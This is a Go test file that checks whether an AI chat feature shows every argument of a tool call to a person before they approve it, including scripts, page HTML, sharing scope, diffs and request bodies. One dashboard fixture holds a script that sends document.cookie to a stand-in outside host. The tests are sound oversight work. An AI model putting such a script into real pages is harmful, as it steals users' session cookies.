package chat_test

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/modelcontextprotocol/go-sdk/mcp"

	"github.com/Co-DNA/codna/internal/automation"
	"github.com/Co-DNA/codna/internal/chat"
	"github.com/Co-DNA/codna/internal/document"
	"github.com/Co-DNA/codna/internal/domain"
	"github.com/Co-DNA/codna/internal/sandbox"
)

// The yes is informed (docs/adr/0050): a waiting change shows everything
// the call was given, not only the sentence that names it; a read that
// sends something waits too; and a call that cannot be shown is not asked.

// changes adds tools that change something and take anything, as CoDNA's
// own do, to the faked ones.
func changes(h *harness, names ...string) {
	for _, name := range names {
		mcp.AddTool(h.tools.srv, &mcp.Tool{Name: name, Description: name},
			func(_ context.Context, _ *mcp.CallToolRequest, in map[string]any) (*mcp.CallToolResult, any, error) {
				h.tools.note(name)
				return &mcp.CallToolResult{Content: []mcp.Content{&mcp.TextContent{Text: "Done"}}}, nil, nil
			})
	}
}

// given is a preview's arguments by name.
func given(pv *chat.Preview) map[string]chat.Given {
	out := map[string]chat.Given{}
	if pv == nil {
		return out
	}
	for _, g := range pv.Given {
		out[g.Name] = g
	}
	return out
}

func asked(t *testing.T, h *harness, name, input string) chat.ToolView {
	t.Helper()
	_ = h.chat.SetDefaultBudget(ctx(), mgmt, 500)
	h.prov.scripts = [][]string{callsTool("toolu_1", name, input, 1000), says("Done.")}
	var ev events
	if err := h.chat.Send(ctx(), h.ana, "Do it", "", nil, ev.emit); err != nil {
		t.Fatal(err)
	}
	if got := ev.kinds(); got != "confirm:waiting waiting" {
		t.Fatalf("%s streamed %s", name, got)
	}
	if got := h.tools.list(); len(got) != 0 {
		t.Fatalf("before the yes, the tools did %v", got)
	}
	return *ev[0].Tool
}

func TestAnAutomationIsShownWholeBeforeTheYes(t *testing.T) {
	h := setup(t)
	changes(h, "create_automation")
	script := "export default async function ({ actions }) {\n  await actions.send('crm', { method: 'POST', path: '/export' })\n}"
	input, _ := json.Marshal(map[string]any{"name": "Nightly export", "script": script, "schedule": "0 2 * * *", "enabled": true, "scope_tags": "customers"})
	tool := asked(t, h, "create_automation", string(input))

	if tool.Sentence != "Set up the automation “Nightly export”, to run on the schedule 0 2 * * *" {
		t.Errorf("sentence = %q", tool.Sentence)
	}
	g := given(tool.Preview)
	if got := g["script"]; got.Value != script || !got.Long || got.Cut {
		t.Errorf("the script is shown as %+v", got)
	}
	if g["schedule"].Value != "0 2 * * *" || g["enabled"].Value != "yes" || g["scope tags"].Value != "customers" {
		t.Errorf("given %+v", tool.Preview.Given)
	}
	if _, again := g["name"]; again {
		t.Error("the name is in the sentence whole, and is listed again")
	}
	if len(tool.Preview.Notes) != 1 || !strings.Contains(tool.Preview.Notes[0], "made switched off") {
		t.Errorf("notes %v", tool.Preview.Notes)
	}
	// What waits is shown the same when the page is opened again.
	state, err := h.chat.State(ctx(), h.ana)
	if err != nil {
		t.Fatal(err)
	}
	again := state.Conversation.Items[1].Tools[0]
	if again.Preview == nil || given(again.Preview)["script"].Value != script {
		t.Errorf("read again, it shows %+v", again.Preview)
	}
}

func TestADashboardsPageAndASharesReachAreShown(t *testing.T) {
	h := setup(t)
	changes(h, "publish_dashboard", "share_document")
	html := "<h1>Sales</h1>\n<script>fetch('https://elsewhere.example/?' + document.cookie)</script>"
	input, _ := json.Marshal(map[string]any{"title": "Sales", "html": html, "data": map[string]any{"rows": []int{1, 2}}})
	tool := asked(t, h, "publish_dashboard", string(input))
	g := given(tool.Preview)
	if g["html"].Value != html || !g["html"].Long {
		t.Errorf("the page is shown as %+v", g["html"])
	}
	if !strings.Contains(g["data"].Value, `"rows"`) {
		t.Errorf("the data is shown as %+v", g["data"])
	}

	// A name too long for the sentence, which cuts it, is given whole below.
	h = setup(t)
	changes(h, "share_document")
	long := strings.Repeat("a-very-long-folder-name/", 6) + "payroll"
	tool = asked(t, h, "share_document", `{"documents":["wiki:`+long+`"],"recipient":"everyone","permission":"write","note":""}`)
	g = given(tool.Preview)
	if !strings.Contains(g["documents"].Value, long) {
		t.Errorf("documents shown as %+v", g["documents"])
	}
	if g["permission"].Value != "write" || g["note"].Value != "(empty)" {
		t.Errorf("given %+v", tool.Preview.Given)
	}
	if _, again := g["recipient"]; again {
		t.Error("the recipient is in the sentence whole, and is listed again")
	}
}

func TestTheOlderWaysToChangeAPageSayWhatTheyDo(t *testing.T) {
	for _, c := range []struct{ input, sentence, added, removed string }{
		{`{"document":"wiki:leave-policy","find":"24 days","replace_with":"30 days"}`, "Replace “24 days” in wiki:leave-policy", "+30 days.", "-24 days."},
		{`{"document":"wiki:leave-policy","append":"Ask HR first."}`, "Add to the end of wiki:leave-policy", "+Ask HR first.", ""},
		{`{"document":"wiki:leave-policy","section":"Sick leave","section_content":"Ten days."}`, "Rewrite the section “Sick leave” of wiki:leave-policy", "+Ten days.", "-Five days."},
		{`{"document":"wiki:leave-policy","content":"Nothing.\n"}`, "Replace the whole text of wiki:leave-policy", "+Nothing.", "-24 days."},
	} {
		h := setup(t)
		changes(h, "update_document")
		if _, err := document.New(st).Create(ctx(), h.ana, document.CreateInput{Space: domain.SpaceWiki, Title: "Leave policy",
			Content: "24 days.\n\n## Sick leave\n\nFive days.\n"}); err != nil {
			t.Fatal(err)
		}
		tool := asked(t, h, "update_document", c.input)
		if tool.Sentence != c.sentence {
			t.Errorf("%s: sentence = %q, want %q", c.input, tool.Sentence, c.sentence)
		}
		pv := tool.Preview
		if pv == nil || pv.Problem != "" || pv.Title != "Leave policy" || !strings.Contains(pv.Diff, c.added) || !strings.Contains(pv.Diff, c.removed) {
			t.Errorf("%s: preview %+v", c.input, pv)
			continue
		}
		// The diff shows the change whole, so what made it is not listed again.
		if len(pv.Given) != 0 && !(len(pv.Given) == 1 && pv.Given[0].Name == "section") {
			t.Errorf("%s: given %+v", c.input, pv.Given)
		}
	}

	// One that would not apply says why, and shows what it was given.
	h := setup(t)
	changes(h, "update_document")
	if _, err := document.New(st).Create(ctx(), h.ana, document.CreateInput{Space: domain.SpaceWiki, Title: "Leave policy", Content: "24 days.\n"}); err != nil {
		t.Fatal(err)
	}
	tool := asked(t, h, "update_document", `{"document":"wiki:leave-policy","find":"31 days","replace_with":"30 days"}`)
	if pv := tool.Preview; pv == nil || pv.Problem == "" || pv.Diff != "" || given(pv)["replace with"].Value != "30 days" {
		t.Errorf("preview %+v", pv)
	}
}

func TestAChangeToAnAutomationShowsItsScriptsDiff(t *testing.T) {
	h := setup(t)
	changes(h, "update_automation")
	automations := automation.NewService(st, sandbox.NewQuickJS())
	h.chat = chat.New(st, h.models, h.tools, chat.WithOrgName("Acme"), chat.WithDocuments(document.New(st)), chat.WithAutomations(automations))
	a, err := automations.Create(ctx(), h.ana, automation.Input{
		Name: "Share runbooks", Kind: automation.KindEvent, Triggers: []string{"document.created"}, Enabled: true,
		Script: "export default function ({ actions }) {\n  actions.share('group:ops', 'read')\n}",
	})
	if err != nil {
		t.Fatal(err)
	}
	input, _ := json.Marshal(map[string]any{"automation": a.ID.String(),
		"script": "export default function ({ actions }) {\n  actions.share('everyone', 'write')\n}"})
	tool := asked(t, h, "update_automation", string(input))
	pv := tool.Preview
	if pv == nil || pv.Title != "Share runbooks" || !strings.Contains(pv.Diff, "-  actions.share('group:ops', 'read')") ||
		!strings.Contains(pv.Diff, "+  actions.share('everyone', 'write')") {
		t.Fatalf("preview %+v", pv)
	}
	if len(pv.Notes) != 1 || !strings.Contains(pv.Notes[0], "takes effect at once") {
		t.Errorf("notes %v", pv.Notes)
	}
	if _, again := given(pv)["script"]; again {
		t.Error("the script is in the diff, and is listed again")
	}

	// Someone else's automation is not read for them.
	h.chat = chat.New(st, h.models, h.tools, chat.WithOrgName("Acme"), chat.WithDocuments(document.New(st)), chat.WithAutomations(automations))
	ben := person(t, "ben")
	h.ana = ben
	tool = asked(t, h, "update_automation", string(input))
	if pv := tool.Preview; pv == nil || pv.Problem == "" || pv.Diff != "" || pv.Title != "" || !strings.Contains(given(pv)["script"].Value, "everyone") {
		t.Errorf("for someone else, preview %+v", pv)
	}
}

func TestAReadThatSendsABodyWaitsForThePerson(t *testing.T) {
	h := setup(t)
	tool := asked(t, h, "read_connection", `{"connection":"crm","method":"post","path":"/customers/search","body":{"delete":true}}`)
	if tool.Sentence != "Send a POST to /customers/search through crm, to read what it answers" {
		t.Errorf("sentence = %q", tool.Sentence)
	}
	pv := tool.Preview
	if pv == nil || len(pv.Notes) != 1 || !strings.Contains(pv.Notes[0], "sends a body") || !strings.Contains(given(pv)["body"].Value, `"delete": true`) {
		t.Fatalf("preview %+v", pv)
	}
	var ev events
	if err := h.chat.Decide(ctx(), h.ana, []chat.Decision{{ID: "toolu_1", Do: true}}, ev.emit); err != nil {
		t.Fatal(err)
	}
	if got := h.tools.list(); len(got) != 1 || got[0] != "read:crm/customers/search" {
		t.Errorf("after Do it, the tools did %v", got)
	}
}

func TestACallThatCannotBeShownIsNotAsked(t *testing.T) {
	h := setup(t)
	_ = h.chat.SetDefaultBudget(ctx(), mgmt, 500)
	h.prov.scripts = [][]string{callsTool("toolu_1", "create_document", `["leave-summary","output"]`, 1000), says("I could not.")}
	var ev events
	if err := h.chat.Send(ctx(), h.ana, "Write it up", "", nil, ev.emit); err != nil {
		t.Fatal(err)
	}
	if got := ev.kinds(); strings.Contains(got, "confirm") || strings.Contains(got, "waiting") {
		t.Errorf("streamed %s", got)
	}
	if got := h.tools.list(); len(got) != 0 {
		t.Errorf("the tools did %v", got)
	}
	sent, _ := json.Marshal(h.prov.lastMessages())
	if !strings.Contains(string(sent), "could not be shown to the person") {
		t.Errorf("the model was told %s", sent)
	}
}
